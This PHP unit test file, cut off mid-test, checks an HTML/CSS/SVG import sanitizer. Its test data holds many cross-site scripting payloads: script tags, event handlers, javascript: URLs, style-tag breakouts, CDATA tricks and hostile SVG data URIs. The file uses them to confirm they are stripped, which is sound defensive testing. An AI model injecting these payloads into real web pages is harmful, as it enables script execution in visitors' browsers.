<?php

declare(strict_types=1);

namespace OxyHtmlConverter\Tests\Unit\Import;

use InvalidArgumentException;
use OxyHtmlConverter\Import\DialectPayload;
use OxyHtmlConverter\Import\DialectSanitizer;
use OxyHtmlConverter\Import\SanitizerFinding;
use PHPUnit\Framework\Attributes\DataProvider;
use PHPUnit\Framework\TestCase;

final class DialectSanitizerTest extends TestCase
{
    private DialectSanitizer $sanitizer;

    protected function setUp(): void
    {
        parent::setUp();
        $this->sanitizer = new DialectSanitizer();
    }

    public function testRemovesAllBannedHtmlElementsIncludingPlaintextAndXmp(): void
    {
        $html = '<div class="ohc-root">'
            . '<script>alert(1)</script>'
            . '<style>.evil{color:red}</style>'
            . '<link rel="stylesheet" href="https://evil.test/x.css">'
            . '<meta name="viewport" content="x">'
            . '<base href="https://evil.test/">'
            . '<title>Hijacked</title>'
            . '<noscript><img src="x" onerror="alert(1)"></noscript>'
            . '<template><script>boom()</script></template>'
            . '<object data="https://evil.test/a.swf"></object>'
            . '<embed src="https://evil.test/b.swf">'
            . '<applet code="Evil.class"></applet>'
            . '<frameset><frame src="https://evil.test/f"></frameset>'
            . '<xmp><img src=x onerror=alert(1)></xmp>'
            . '<noembed><b>x</b></noembed>'
            . '<noframes><b>y</b></noframes>'
            . '<p>Zażółć gęślą jaźń 🚀</p>'
            . '<plaintext><img src=x onerror=alert(2)>'
            . '</div>';

        $result = $this->sanitizer->sanitize(new DialectPayload($html));

        foreach (['<script', '<style', '<link', '<meta', '<base', '<title', '<noscript', '<template', '<object', '<embed', '<applet', '<frame', '<frameset', '<xmp', '<noembed', '<noframes', '<plaintext'] as $banned) {
            $this->assertStringNotContainsString($banned, strtolower($result->html));
        }

        $this->assertStringContainsString('<p>Zażółć gęślą jaźń 🚀</p>', $result->html);

        $finding = $this->findByType($result->findings, 'removed_element');
        $this->assertNotNull($finding);
        $this->assertGreaterThanOrEqual(16, $finding->count);
    }

    public function testIframeRemovedWithoutCommentPlaceholderAndKeptOnlyWhenStrictHttpsAllowed(): void
    {
        $html = '<div class="ohc-wrap"><iframe src="https://example.com/embed"></iframe></div>';

        $defaultRes = $this->sanitizer->sanitize(new DialectPayload($html));
        $this->assertStringNotContainsString('<iframe', strtolower($defaultRes->html));
        $this->assertStringNotContainsString('<!--', $defaultRes->html);
        $this->assertSame(1, $this->findByType($defaultRes->findings, 'removed_iframe')?->count);

        $mixed = '<div class="ohc-wrap">'
            . '<iframe src="https://player.vimeo.com/video/123" srcdoc="<script>alert(1)</script>" onload="evil()" style="border:0"></iframe>'
            . '<iframe src="http://insecure.example/embed"></iframe>'
            . '<iframe src="javascript:alert(1)"></iframe>'
            . '<iframe></iframe>'
            . '</div>';

        $allowedRes = $this->sanitizer->sanitize(new DialectPayload($mixed), ['allowIframes' => true]);
        $this->assertStringContainsString('src="https://player.vimeo.com/video/123"', $allowedRes->html);
        $this->assertStringNotContainsString('srcdoc', strtolower($allowedRes->html));
        $this->assertStringNotContainsString('onload', strtolower($allowedRes->html));
        $this->assertStringNotContainsString('style=', strtolower($allowedRes->html));
        $this->assertStringNotContainsString('http://insecure.example', $allowedRes->html);
        $this->assertStringNotContainsString('<!--', $allowedRes->html);
        $this->assertSame(3, $this->findByType($allowedRes->findings, 'removed_iframe')?->count);
    }

    public function testRemovesEventHandlersSrcdocPingSpoofedMarkerAndScriptFormaction(): void
    {
        $html = '<form action="https://example.com/submit">'
            . '<button onclick="steal()" onmouseover="x()" formaction="javascript:alert(1)">Bad</button>'
            . '<button formaction="https://example.com/ok">Good</button>'
            . '<div onanimationstart="x()" srcdoc="<p>x</p>" data-ohc-import="forged123456">Text</div>'
            . '<a href="https://example.com/ok" ping="https://tracker.example/p">Link</a>'
            . '</form>';

        $result = $this->sanitizer->sanitize(new DialectPayload($html));

        $lower = strtolower($result->html);
        $this->assertStringNotContainsString('onclick', $lower);
        $this->assertStringNotContainsString('onmouseover', $lower);
        $this->assertStringNotContainsString('onanimationstart', $lower);
        $this->assertStringNotContainsString('srcdoc', $lower);
        $this->assertStringNotContainsString('ping=', $lower);
        $this->assertStringNotContainsString('data-ohc-import', $lower);
        $this->assertStringNotContainsString('javascript:', $lower);
        $this->assertStringContainsString('formaction="https://example.com/ok"', $result->html);

        $this->assertSame(7, $this->findByType($result->findings, 'removed_attribute')?->count);
        $this->assertNotNull($this->findByType($result->findings, 'external_form_action'));
    }

    public function testStripsAllVendorBdMarkerAttributesAndReportsThem(): void
    {
        $html = '<div bd-loop="posts" bd-limit="999" bd-animate="fadeUp">'
            . '<article bd-woo="product"><h3 bd-bind="title">Title</h3><img bd-src="featured_image" src="/img.png"></article>'
            . '</div>';

        $result = $this->sanitizer->sanitize(new DialectPayload($html));

        $this->assertStringNotContainsString('bd-loop', $result->html);
        $this->assertStringNotContainsString('bd-limit', $result->html);
        $this->assertStringNotContainsString('bd-animate', $result->html);
        $this->assertStringNotContainsString('bd-woo', $result->html);
        $this->assertStringNotContainsString('bd-bind', $result->html);
        $this->assertStringNotContainsString('bd-src', $result->html);
        $this->assertStringContainsString('src="/img.png"', $result->html);

        $markerFinding = $this->findByType($result->findings, 'removed_vendor_marker');
        $this->assertNotNull($markerFinding);
        $this->assertSame(6, $markerFinding->count);
    }

    public function testUnifiedUrlPolicyIsConsistentAcrossHtmlCssImportAndSvgStyle(): void
    {
        $html = '<div>'
            . '<a id="a-https" href="https://example.com/p">1</a>'
            . '<a id="a-http" href="http://example.com/p">2</a>'
            . '<a id="a-rel" href="/docs/intro">3</a>'
            . '<a id="a-proto" href="//cdn.example.com/p">4</a>'
            . '<a id="a-frag" href="#section-1">5</a>'
            . '<a id="a-mail" href="mailto:hi@example.com">6</a>'
            . '<a id="a-tel" href="tel:+123456789">7</a>'
            . '<img id="img-http" src="http://insecure.example/a.png" alt="no">'
            . '<img id="img-png" src="data:image/png;base64,iVBORw0KGgo=" alt="png">'
            . '<img id="img-avif" src="data:image/avif;base64,AAAA" alt="avif">'
            . '<img id="img-svg" src="data:image/svg+xml,<svg/>" alt="svg">'
            . '<svg viewBox="0 0 10 10">'
            . '<path style="fill: url(#grad1); mask: url(https://cdn.example.com/m.png)" d="M0 0"></path>'
            . '<rect style="fill: url(http://insecure.example/x.png)" width="5" height="5"></rect>'
            . '<circle style="fill: url(data:image/svg+xml,<svg/>)" r="2"></circle>'
            . '</svg>'
            . '</div>';

        $css = "@import url('https://fonts.googleapis.com/css2?family=Inter');\n"
            . "@import url('http://insecure.example/font.css');\n"
            . "@import url('//fonts.bunny.net/css?family=inter:400');\n"
            . ".ohc-a { background: url(https://cdn.example.com/bg.webp); }\n"
            . ".ohc-b { background: url(http://insecure.example/bg.png); color: red; }\n"
            . ".ohc-c { background: url(data:image/webp;base64,UklGR); }\n"
            . ".ohc-d { background: url(data:font/woff2;base64,d09GMg); }\n"
            . ".ohc-e { background: url(data:application/font-woff;base64,d09G); }\n"
            . ".ohc-f { background: url(data:font/svg+xml;base64,PHN2Zz4=); opacity: 1; }\n"
            . ".ohc-g { background: url(data:text/html,<script>1</script>); opacity: 0.5; }\n";

        $result = $this->sanitizer->sanitize(new DialectPayload($html, $css));

        // http: allowed ONLY on <a href>, neutralised on <img src>, CSS url(), @import, SVG style.
        $this->assertStringContainsString('href="http://example.com/p"', $result->html);
        $this->assertStringContainsString('href="https://example.com/p"', $result->html);
        $this->assertStringContainsString('href="/docs/intro"', $result->html);
        $this->assertStringContainsString('href="https://cdn.example.com/p"', $result->html);
        $this->assertStringContainsString('href="#section-1"', $result->html);
        $this->assertStringContainsString('href="mailto:hi@example.com"', $result->html);
        $this->assertStringContainsString('href="tel:+123456789"', $result->html);
        $this->assertStringContainsString('data:image/png;base64,iVBORw0KGgo=', $result->html);
        $this->assertStringContainsString('data:image/avif;base64,AAAA', $result->html);
        $this->assertStringContainsString('url(#grad1)', $result->html);
        $this->assertStringContainsString('url(https://cdn.example.com/m.png)', $result->html);

        $this->assertStringNotContainsString('http://insecure.example', $result->html);
        $this->assertStringNotContainsString('data:image/svg+xml', $result->html);

        $this->assertStringContainsString('https://fonts.googleapis.com/css2?family=Inter', $result->leftoverCss);
        $this->assertStringContainsString('https://fonts.bunny.net/css?family=inter:400', $result->leftoverCss);
        $this->assertStringNotContainsString('//fonts.bunny.net', str_replace('https://fonts.bunny.net', '', $result->leftoverCss));
        $this->assertStringNotContainsString('http://insecure.example', $result->leftoverCss);
        $this->assertStringNotContainsString('http://insecure.example', $result->css);
        $this->assertStringContainsString('url(https://cdn.example.com/bg.webp)', $result->css);
        $this->assertStringContainsString('.ohc-b { color: red; }', $result->css);
        $this->assertStringContainsString('data:image/webp;base64,UklGR', $result->css);
        $this->assertStringContainsString('data:font/woff2;base64,d09GMg', $result->css);
        $this->assertStringContainsString('data:application/font-woff;base64,d09G', $result->css);
        $this->assertStringNotContainsString('font/svg+xml', $result->css);
        $this->assertStringNotContainsString('data:text/html', $result->css);
    }

    public function testSvgRemovesDangerousSmilAndKeepsHarmlessSmilAndSvgTitle(): void
    {
        $html = '<svg viewBox="0 0 24 24">'
            . '<title>Brand Logo</title>'
            . '<path d="M0 0">'
            . '<animate attributeName="opacity" values="0;1;0" dur="2s" repeatCount="indefinite"></animate>'
            . '<animateTransform attributeName="transform" type="rotate" from="0 12 12" to="360 12 12" dur="1s"></animateTransform>'
            . '</path>'
            . '<a><animate attributeName="href" values="javascript:alert(1)"></animate><text>bad1</text></a>'
            . '<a><set attributeName="xlink:href" to="javascript:alert(2)"></set><text>bad2</text></a>'
            . '<rect><animate attributeName="onclick" to="alert(3)"></animate></rect>'
            . '<rect><animateMotion path="M0 0" values="0;java&#x09;script:alert(4)"></animateMotion></rect>'
            . '<rect><animateTransform attributeName="onmouseover" from="x" to="y"></animateTransform></rect>'
            . '<script>alert(5)</script>'
            . '<foreignObject><div>evil</div></foreignObject>'
            . '<use href="https://evil.test/sprite.svg#a"></use>'
            . '<use href="#safe-symbol"></use>'
            . '</svg>';

        $result = $this->sanitizer->sanitize(new DialectPayload($html));

        // Harmless SMIL and SVG <title> survive.
        $this->assertStringContainsString('<title>Brand Logo</title>', $result->html);
        $this->assertStringContainsString('attributename="opacity"', strtolower($result->html));
        $this->assertStringContainsString('attributename="transform"', strtolower($result->html));
        $this->assertStringContainsString('#safe-symbol', $result->html);

        // Dangerous SMIL, script, foreignObject, external use are removed.
        $this->assertStringNotContainsString('javascript:', strtolower($result->html));
        $this->assertStringNotContainsString('onclick', strtolower($result->html));
        $this->assertStringNotContainsString('onmouseover', strtolower($result->html));
        $this->assertStringNotContainsString('<script', strtolower($result->html));
        $this->assertStringNotContainsString('foreignobject', strtolower($result->html));
        $this->assertStringNotContainsString('evil.test/sprite.svg', $result->html);

        $smilFinding = $this->findByType($result->findings, 'removed_unsafe_svg_smil');
        $this->assertNotNull($smilFinding);
        $this->assertSame(5, $smilFinding->count);
    }

    public function testCssNeutralizesStyleClosersPreservesPropertySyntaxAndRejectsCdataMarkers(): void
    {
        $nestedBreakout = '.ohc-a { content: "</sty</sty</style>le>le><img src=x onerror=alert(31)>"; --x: </style><img src=x onerror=alert(34)>; }';
        $leftoverRange = "@property --ohc-gradient-angle { syntax: \"<angle>\"; initial-value: 0deg; inherits: false; }\n"
            . '@media (width < 768px) { .ohc-a { content: "</sty</sty</style>le>le>"; } }';

        $result = $this->sanitizer->sanitize(new DialectPayload('<div class="ohc-a">ok</div>', $nestedBreakout, $leftoverRange));

        $this->assertStringNotContainsString('</', $result->css);
        $this->assertStringNotContainsString('</', $result->leftoverCss);
        $this->assertStringNotContainsString('</style', strtolower($result->css));
        $this->assertStringNotContainsString('</style', strtolower($result->leftoverCss));
        $this->assertStringContainsString('\\3c /', $result->css);
        $this->assertStringContainsString('\\3c /', $result->leftoverCss);

        // RC-7: @property syntax "<angle>" and media range "<" survive byte-exact.
        $this->assertStringContainsString('@property --ohc-gradient-angle { syntax: "<angle>"; initial-value: 0deg; inherits: false; }', $result->leftoverCss);
        $this->assertStringContainsString('@media (width < 768px)', $result->leftoverCss);

        // Clean prefixed @property alone emits zero findings.
        $propOnly = $this->sanitizer->sanitize(new DialectPayload(
            '<div class="ohc-a">ok</div>',
            '',
            '@property --ohc-gradient-angle { syntax: "<angle>"; initial-value: 0deg; inherits: false; }'
        ));
        $this->assertSame('@property --ohc-gradient-angle { syntax: "<angle>"; initial-value: 0deg; inherits: false; }', $propOnly->leftoverCss);
        $this->assertSame([], $propOnly->findings);

        // Closing </div> inside <style> must also be neutralized so libxml2 cannot break out.
        $divBreakout = $this->sanitizer->sanitize(new DialectPayload(
            '<div class="ohc-a">ok</div>',
            '.ohc-a { content: "</div><img src=x onerror=alert(1)>"; }'
        ));
        $this->assertStringNotContainsString('</div>', strtolower($divBreakout->css));
        $this->assertSame([], VendorReparse::replayAndInspect($divBreakout->html, $divBreakout->css, $divBreakout->leftoverCss)['violations']);

        $reparse = VendorReparse::replayAndInspect($result->html, $result->css, $result->leftoverCss);
        $this->assertSame([], $reparse['violations']);
        $this->assertSame(1, $reparse['styleCount']);

        // Reject CDATA in dialect CSS.
        try {
            $this->sanitizer->sanitize(new DialectPayload('<p>x</p>', '.ohc-a { content: "</sty<![CDATA[le><img src=x onerror=alert(32)>"; }'));
            $this->fail('Expected InvalidArgumentException for CDATA in dialect CSS.');
        } catch (InvalidArgumentException $e) {
            $this->assertStringContainsString('CDATA', $e->getMessage());
        }

        // Reject CDATA closer in leftover CSS.
        try {
            $this->sanitizer->sanitize(new DialectPayload('<p>x</p>', '', '.ohc-a { color: red; } ]]>'));
            $this->fail('Expected InvalidArgumentException for ]]> in leftover CSS.');
        } catch (InvalidArgumentException $e) {
            $this->assertStringContainsString('CDATA', $e->getMessage());
        }

        // Reject comment-split ]/*c*/]> that reassembles into ]]> after comment stripping.
        try {
            $this->sanitizer->sanitize(new DialectPayload('<p>x</p>', '.ohc-a { --x: ]/*c*/]>; }'));
            $this->fail('Expected InvalidArgumentException for comment-split ]]>.');
        } catch (InvalidArgumentException $e) {
            $this->assertStringContainsString('CDATA', $e->getMessage());
        }
    }

    public function testSafeSvgDataUrisAllowedOnlyInCssImagePropertiesAndHostileVariantsRejected(): void
    {
        $noiseSvg = "data:image/svg+xml,%3Csvg viewBox='0 0 512 512' xmlns='http://www.w3.org/2000/svg'%3E%3Cfilter id='n'%3E%3CfeTurbulence type='fractalNoise' baseFrequency='0.75'/%3E%3C/filter%3E%3Crect width='512' height='512' filter='url(%23n)' opacity='0.08'/%3E%3C/svg%3E";
        $rawUtf8Svg = "data:image/svg+xml;utf8,<svg xmlns='http://www.w3.org/2000/svg'><rect width='4' height='4'/></svg>";
        $safeB64Svg = 'data:image/svg+xml;base64,' . base64_encode('<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 10 10"><path d="M0 0h10v10H0z"/></svg>');
        $safeFragUseSvg = 'data:image/svg+xml;base64,' . base64_encode('<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink"><defs><circle id="c" r="4"/></defs><use xlink:href="#c"/></svg>');

        $css = ".ohc-bg { background: url(\"{$noiseSvg}\"); }\n"
            . ".ohc-bgi { background-image: url(\"{$rawUtf8Svg}\"); }\n"
            . ".ohc-mask { mask: url(\"{$safeB64Svg}\"); mask-image: url(\"{$safeFragUseSvg}\"); }\n"
            . ".ohc-list { list-style-image: url(\"{$safeB64Svg}\"); }\n"
            . ".ohc-border { border-image: url(\"{$safeB64Svg}\") 10 round; }\n"
            . ".ohc-content::before { content: url(\"{$safeB64Svg}\"); }\n"
            . ".ohc-cursor { cursor: url(\"{$safeB64Svg}\"), pointer; }\n"
            // Non-image properties MUST STILL reject data:image/svg+xml!
            . ".ohc-var { --my-icon: url(\"{$safeB64Svg}\"); opacity: 1; }\n"
            . ".ohc-fill { fill: url(\"{$safeB64Svg}\"); opacity: 1; }\n"
            . "@font-face { font-family: Bad; src: url(\"{$safeB64Svg}\"); }\n";

        $html = '<div class="ohc-bg">'
            . '<img src="' . htmlspecialchars($safeB64Svg, ENT_QUOTES) . '" alt="blocked-in-html">'
            . '<a href="' . htmlspecialchars($safeB64Svg, ENT_QUOTES) . '">blocked-href</a>'
            . '<svg viewBox="0 0 10 10"><rect style="background-image: url(' . htmlspecialchars($safeB64Svg, ENT_QUOTES) . ')" width="5" height="5"></rect></svg>'
            . '</div>';

        $res = $this->sanitizer->sanitize(new DialectPayload($html, $css));

        // Allowed CSS image properties keep their safe SVG data URIs.
        $this->assertStringContainsString('ohc-bg { background: url("data:image/svg+xml,', $res->css);
        $this->assertStringContainsString('ohc-bgi { background-image: url("data:image/svg+xml;utf8,', $res->css);
        $this->assertStringContainsString('ohc-mask { mask: url("data:image/svg+xml;base64,', $res->css);
        $this->assertStringContainsString('mask-image: url("data:image/svg+xml;base64,', $res->css);
        $this->assertStringContainsString('ohc-list { list-style-image: url("data:image/svg+xml;base64,', $res->css);
        $this->assertStringContainsString('ohc-border { border-image: url("data:image/svg+xml;base64,', $res->css);
        $this->assertStringContainsString('ohc-content::before { content: url("data:image/svg+xml;base64,', $res->css);
        $this->assertStringContainsString('ohc-cursor { cursor: url("data:image/svg+xml;base64,', $res->css);

        // Non-image CSS properties and @font-face reject SVG data URIs.
        $this->assertStringContainsString('.ohc-var { opacity: 1; }', $res->css);
        $this->assertStringNotContainsString('--my-icon', $res->css);
        $this->assertStringContainsString('.ohc-fill { opacity: 1; }', $res->css);
        $this->assertStringNotContainsString('fill:', $res->css);
        $this->assertStringNotContainsString('src:', $res->leftoverCss);
        $this->assertStringNotContainsString('data:image/svg+xml', $res->leftoverCss);

        // HTML attributes & SVG inline style STILL reject SVG data URIs.
        $this->assertStringNotContainsString('data:image/svg+xml', $res->html);

        // VendorReparse passes cleanly with zero violations.
        $this->assertSame([], VendorReparse::replayAndInspect($res->html, $res->css, $res->leftoverCss)['violations']);
    }

    #[DataProvider('hostileSvgDataUriProvider')]
    public function testRejectsHostileSvgDataUrisInCssImageProperties(string $svgDataUri): void
    {
        $css = '.ohc-hostile { background-image: url("' . str_replace('"', '\\"', $svgDataUri) . '"); color: red; }';
        $res = $this->sanitizer->sanitize(new DialectPayload('<div class="ohc-hostile">x</div>', $css));

        $this->assertStringContainsString('.ohc-hostile { color: red; }', $res->css);
        $this->assertStringNotContainsString('background-image', $res->css);
        $this->assertNotNull($this->findByType($res->findings, 'stripped_unsafe_css'));
    }

    /**
     * @return array<string, array{0: string}>
     */
    public static function hostileSvgDataUriProvider(): array
    {
        return [
            'script tag utf8' => ['data:image/svg+xml,<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>'],
            'script tag mixed case' => ['data:image/svg+xml,<svg xmlns="http://www.w3.org/2000/svg"><ScRiPt>alert(1)</ScRiPt></svg>'],
            'script tag percent encoded' => ['data:image/svg+xml,%3Csvg%20xmlns=%22http://www.w3.org/2000/svg%22%3E%3Cscript%3Ealert(1)%3C/script%3E%3C/svg%3E'],
            'script tag base64' => ['data:image/svg+xml;base64,' . base64_encode('<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>')],
            'onload handler utf8' => ['data:image/svg+xml,<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"></svg>'],
            'onload handler mixed case base64' => ['data:image/svg+xml;base64,' . base64_encode('<svg xmlns="http://www.w3.org/2000/svg" OnLoAd="alert(1)"><rect/></svg>')],
            'entity-encoded script' => ['data:image/svg+xml,<svg xmlns="http://www.w3.org/2000/svg">&#x3c;script&#x3e;alert(1)&#x3c;/script&#x3e;</svg>'],
            'entity-encoded javascript href' => ['data:image/svg+xml,<svg xmlns="http://www.w3.org/2000/svg"><a href="java&#x09;script:alert(1)"><rect/></a></svg>'],
            'foreignObject' => ['data:image/svg+xml;base64,' . base64_encode('<svg xmlns="http://www.w3.org/2000/svg"><foreignObject><div xmlns="http://www.w3.org/1999/xhtml">hi</div></foreignObject></svg>')],
            'external href https' => ['data:image/svg+xml;base64,' . base64_encode('<svg xmlns="http://www.w3.org/2000/svg"><image href="https://evil.example/track.png"/></svg>')],
            'external xlink:href https' => ['data:image/svg+xml;base64,' . base64_encode('<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink"><use xlink:href="https://evil.example/sprite.svg#a"/></svg>')],
            'external css url inside style' => ['data:image/svg+xml;base64,' . base64_encode('<svg xmlns="http://www.w3.org/2000/svg"><style>rect{fill:url(https://evil.example/x)}</style><rect/></svg>')],
            'nested data uri in image href' => ['data:image/svg+xml;base64,' . base64_encode('<svg xmlns="http://www.w3.org/2000/svg"><image href="data:image/svg+xml;base64,PHN2Zz48L3N2Zz4="/></svg>')],
            'nested data uri in css style' => ['data:image/svg+xml;base64,' . base64_encode('<svg xmlns="http://www.w3.org/2000/svg"><rect style="background-image:url(data:image/png;base64,AAAA)"/></svg>')],
            'doctype entity expansion' => ['data:image/svg+xml;base64,' . base64_encode('<!DOCTYPE svg [<!ENTITY x "a">]><svg xmlns="http://www.w3.org/2000/svg">&x;</svg>')],
            'xml-stylesheet pi' => ['data:image/svg+xml;base64,' . base64_encode('<?xml-stylesheet type="text/xsl" href="https://evil.example/x.xsl"?><svg xmlns="http://www.w3.org/2000/svg"/>')],
            'dangerous smil animate href' => ['data:image/svg+xml;base64,' . base64_encode('<svg xmlns="http://www.w3.org/2000/svg"><a><set attributeName="href" to="javascript:alert(1)"/></a></svg>')],
            'invalid base64' => ['data:image/svg+xml;base64,!!!not-base64!!!'],
            'non-svg root element' => ['data:image/svg+xml;base64,' . base64_encode('<html><body>hi</body></html>')],
        ];
    }

    public function testEnforcesImportPrefixAcrossHtmlClassesCssSelectorsLeftoverAndKeyframes(): void
    {
        // Valid prefixed HTML, dialect CSS, keyframes, and scoped leftover + excepted at-rules pass.
        $valid = $this->sanitizer->sanitize(new DialectPayload(
            '<div class="ohc-page-abc"><h1 class="ohc-title-1">Hi</h1></div>',
            ".ohc-page-abc { display: block; }\n.ohc-title-1 { animation: ohc-kf-fade 1s; }\n@keyframes ohc-kf-fade { from { opacity: 0; } to { opacity: 1; } }",
            "@import url('https://fonts.googleapis.com/css2?family=Inter');\n"
            . "@font-face { font-family: 'Inter'; src: url('https://cdn.example.com/i.woff2'); }\n"
            . "@property --ohc-angle { syntax: \"<angle>\"; initial-value: 0deg; inherits: false; }\n"
            . "@media (min-width: 768px) { .ohc-page-abc h1 { font-size: 40px; } }"
        ));
        $this->assertStringContainsString('ohc-title-1', $valid->html);
        $this->assertStringContainsString('@keyframes ohc-kf-fade', $valid->css);
        $this->assertStringContainsString('.ohc-page-abc h1 { font-size: 40px; }', $valid->leftoverCss);

        // 1. Unprefixed HTML class rejected with offender listed.
        try {
            $this->sanitizer->sanitize(new DialectPayload('<div class="ohc-root"><span class="site-nav">x</span></div>'));
            $this->fail('Expected rejection for unprefixed HTML class.');
        } catch (InvalidArgumentException $e) {
            $this->assertStringContainsString('ohc-', $e->getMessage());
            $this->assertStringContainsString('site-nav', $e->getMessage());
        }

        // 2. Unprefixed CSS class (including backslash hex escape) rejected.
        try {
            $this->sanitizer->sanitize(new DialectPayload('<div class="ohc-root">x</div>', '.site-header { display: none; } .\73 ite-btn { color: red; }'));
            $this->fail('Expected rejection for unprefixed CSS classes.');
        } catch (InvalidArgumentException $e) {
            $this->assertStringContainsString('.site-header', $e->getMessage());
            $this->assertStringContainsString('.site-btn', $e->getMessage());
        }

        // 3. Unscoped leftover CSS selectors (`body`, `h1`, `:root`, `:not(.ohc-root)`) rejected.
        try {
            $this->sanitizer->sanitize(
                new DialectPayload('<div class="ohc-root">x</div>', '', 'body { margin: 0; } h1 { color: red; } :root { --x: 1; } :not(.ohc-root) { display: none; }')
            );
            $this->fail('Expected rejection for unscoped leftover selectors.');
        } catch (InvalidArgumentException $e) {
            $this->assertStringContainsString('body', $e->getMessage());
            $this->assertStringContainsString('h1', $e->getMessage());
            $this->assertStringContainsString(':root', $e->getMessage());
            $this->assertStringContainsString(':not(.ohc-root)', $e->getMessage());
        }

        // 4. Unprefixed @keyframes rejected.
        try {
            $this->sanitizer->sanitize(
                new DialectPayload('<div class="ohc-root">x</div>', '@keyframes spin { from { opacity: 0; } to { opacity: 1; } }')
            );
            $this->fail('Expected rejection for unprefixed @keyframes.');
        } catch (InvalidArgumentException $e) {
            $this->assertStringContainsString('@keyframes spin', $e->getMessage());
        }

        // 5. Custom requiredPrefix accepted and enforced; invalid prefix rejected.
        $custom = $this->sanitizer->sanitize(
            new DialectPayload('<div class="site-hero">ok</div>', '.site-hero { color: navy; }'),
            ['requiredPrefix' => 'site-']
        );
        $this->assertStringContainsString('site-hero', $custom->css);

        $this->expectException(InvalidArgumentException::class);
        $this->sanitizer->sanitize(new DialectPayload('<div class="ohc-a">x</div>'), ['requiredPrefix' => 'nohyphen']);
    }

    public function testHtmlFixpointRejectionWhenRoundsAreExhausted(): void
    {
        $this->expectException(InvalidArgumentException::class);
        $this->expectExceptionMessage('fixpoint');

        // Dirty input needs at least 2 passes (transform + confirm fixpoint); cap at 1 rejects it.
        $this->sanitizer->sanitize(
            new DialectPayload('<div><script>alert(1)</script><p>hi</p></div>'),
            ['maxFixpointRounds' => 1]
        );
    }

    public function testDialectGrammarMediaPrefixesKeyframesValidationAndCustomPropertyBraces(): void
    {
        $dialectCss = <<<'CSS'
.ohc-hero { display: flex; --x: {a:b}; gap: 16px; }
.ohc-card:hover .ohc-img { transform: scale(1.05); }
.md\:flex { display: flex; }
.w-1\/2::before { content: "a, b { c }"; }
.ohc-a, .ohc-b { color: navy; }
h1 { font-size: 32px; }
#banner { background: #000; }
:root { --brand: #123456; }
@media (max-width: 1119px) {
  .ohc-hero { gap: 12px; }
  h2 { font-size: 20px; }
}
@media screen and (max-width: 767px) {
  .ohc-hero { flex-direction: column; }
}
@media only all and (max-width: 479px) {
  .ohc-hero { padding: 4px; }
}
@media (max-width: 767.98px) {
  .ohc-hero { padding: 8px; }
}
@media (min-width: 768px) {
  .ohc-hero { display: grid; }
}
@keyframes ohc-kf-spin {
  from { opacity: 0; }
  50% { opacity: 0.5; }
  .evil { color: red; }
  to { opacity: 1; }
}
@font-face {
  font-family: "CustomSans";
  src: url("https://cdn.example.com/font.woff2");
}
@supports (display: grid) {
  .ohc-hero { display: grid; }
}
CSS;

        $result = $this->sanitizer->sanitize(
            new DialectPayload('<div class="ohc-hero">hi</div>', $dialectCss),
            ['requiredPrefix' => null]
        );

        // L4: Custom property with `{a:b}` stays intact in dialect CSS.
        $this->assertStringContainsString('.ohc-hero { display: flex; --x: {a:b}; gap: 16px; }', $result->css);
        $this->assertStringContainsString('.md\\:flex { display: flex; }', $result->css);
        $this->assertStringContainsString('.w-1\\/2::before { content: "a, b { c }"; }', $result->css);

        // L3: `screen and (max-width: 767px)` and `only all and (max-width: 479px)` stay in dialect CSS.
        $this->assertStringContainsString('@media (max-width: 1119px)', $result->css);
        $this->assertStringContainsString('@media (max-width: 767px)', $result->css);
        $this->assertStringContainsString('@media (max-width: 479px)', $result->css);

        // 767.98 rounds to 768 (unregistered) -> leftover; min-width -> leftover.
        $this->assertStringNotContainsString('767.98', $result->css);
        $this->assertStringContainsString('@media (max-width: 767.98px)', $result->leftoverCss);
        $this->assertStringContainsString('@media (min-width: 768px)', $result->leftoverCss);

        // L2: `@keyframes` keeps `from`, `50%`, `to`, drops `.evil`.
        $this->assertStringContainsString('@keyframes ohc-kf-spin', $result->css);
        $this->assertStringContainsString('50% { opacity: 0.5; }', $result->css);
        $this->assertStringNotContainsString('.evil', $result->css);
        $this->assertStringNotContainsString('.evil', $result->leftoverCss);

        // Non-dialect rules moved to leftover.
        $this->assertStringContainsString('.ohc-a, .ohc-b { color: navy; }', $result->leftoverCss);
        $this->assertStringContainsString('h1 { font-size: 32px; }', $result->leftoverCss);
        $this->assertStringContainsString('h2 { font-size: 20px; }', $result->leftoverCss);
        $this->assertStringContainsString('@font-face', $result->leftoverCss);
        $this->assertStringContainsString('@supports (display: grid)', $result->leftoverCss);
    }

    public function testCssAtRuleNestingDepthCapAndRuleCountCap(): void
    {
        // Depth 8 is allowed.
        $depth8 = str_repeat('@supports (a:b){', 8) . '.ohc-a{color:red}' . str_repeat('}', 8);
        $ok = $this->sanitizer->sanitize(new DialectPayload('<div class="ohc-a">x</div>', '', $depth8));
        $this->assertStringContainsString('.ohc-a { color: red; }', $ok->leftoverCss);

        // Depth 9 is rejected.
        $depth9 = str_repeat('@supports (a:b){', 9) . '.ohc-a{color:red}' . str_repeat('}', 9);
        try {
            $this->sanitizer->sanitize(new DialectPayload('<div class="ohc-a">x</div>', '', $depth9));
            $this->fail('Expected InvalidArgumentException at nesting depth 9.');
        } catch (InvalidArgumentException $e) {
            $this->assertStringContainsString('depth', strtolower($e->getMessage()));
        }

        // Configurable rule count cap rejects excess rules.
        $elevenRules = str_repeat('.ohc-x { color: red; } ', 11);
        try {
            $this->sanitizer->sanitize(new DialectPayload('<div class="ohc-x">x</div>', $elevenRules), ['maxCssRules' => 10]);
            $this->fail('Expected InvalidArgumentException when exceeding maxCssRules.');
        } catch (InvalidArgumentException $e) {
            $this->assertStringContainsString('rule count', strtolower($e->getMessage()));
        }
    }

    public function testPerformanceBudgetFor8000DeepNestingAndTwoMegabyteStylesheet(): void
    {
        // 1. 8000-deep nested @supports and @media must reject cleanly in < 1s and < 64 MB.
        foreach ([
            str_repeat('@supports (a:b){', 8000) . '.a{color:red}' . str_repeat('}', 8000),
            str_repeat('@media (min-width:1px){', 8000) . '.a{color:red}' . str_repeat('}', 8000),
        ] as $deepCss) {
            $memBefore = memory_get_usage(true);
            $t0 = microtime(true);
            $rejected = false;
            try {
                $this->sanitizer->sanitize(new DialectPayload('<p>x</p>', $deepCss));
            } catch (InvalidArgumentException) {
